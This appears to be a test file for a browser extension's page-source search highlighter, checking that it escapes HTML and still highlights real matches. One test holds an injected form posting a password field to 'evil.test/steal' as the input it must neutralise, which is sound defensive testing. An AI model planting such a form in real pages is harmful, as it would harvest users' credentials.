import { readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import vm from "node:vm";
import test from "node:test";
import assert from "node:assert/strict";
import { JSDOM } from "jsdom";

const popupDir = dirname(fileURLToPath(import.meta.url));

function loadHighlighter() {
  const context = { window: {}, globalThis: {} };
  context.globalThis = context;
  context.window = context;
  vm.runInNewContext(
    readFileSync(join(popupDir, "source-highlight.js"), "utf8"),
    context
  );
  return context.CheckSourceHighlight;
}

test("source search renders attacker markup as text", () => {
  const { highlightSourceSearch } = loadHighlighter();
  const pageSource =
    '<html><body>marker<form id="pwnform" action="https://evil.test/steal"><input name="passwd" type="password"></form><img id="pwn" src="x"></body></html>';
  const highlighted = highlightSourceSearch(pageSource, "marker");

  const dom = new JSDOM('<pre id="sourceDisplay"></pre>');
  const display = dom.window.document.getElementById("sourceDisplay");
  display.innerHTML = highlighted;

  assert.equal(dom.window.document.getElementById("pwnform"), null);
  assert.equal(dom.window.document.getElementById("pwn"), null);
  assert.equal(
    dom.window.document.querySelectorAll('input[type="password"]').length,
    0
  );
  assert.match(display.textContent, /<form id="pwnform"/);
  assert.equal(
    display.querySelectorAll(".source-highlight").length,
    1
  );
  assert.equal(display.querySelector(".source-highlight").textContent, "marker");
});

test("source search still highlights legitimate matches", () => {
  const { highlightSourceSearch } = loadHighlighter();
  const highlighted = highlightSourceSearch(
    "Sign in to your account with loginfmt",
    "loginfmt"
  );
  assert.equal(
    highlighted,
    'Sign in to your account with <span class="source-highlight">loginfmt</span>'
  );
});

test("popup search path uses the sanitizing highlighter", () => {
  const popupJs = readFileSync(join(popupDir, "popup.js"), "utf8");
  const popupHtml = readFileSync(join(popupDir, "popup.html"), "utf8");
  assert.match(popupHtml, /source-highlight\.js/);
  assert.match(popupJs, /highlightSourceSearch/);
  assert.match(
    popupJs,
    /highlighter\.highlightSourceSearch\(this\.pageSourceContent, searchTerm\)/
  );
  assert.doesNotMatch(
    popupJs,
    /const highlightedContent = content\.replace\(/
  );
});
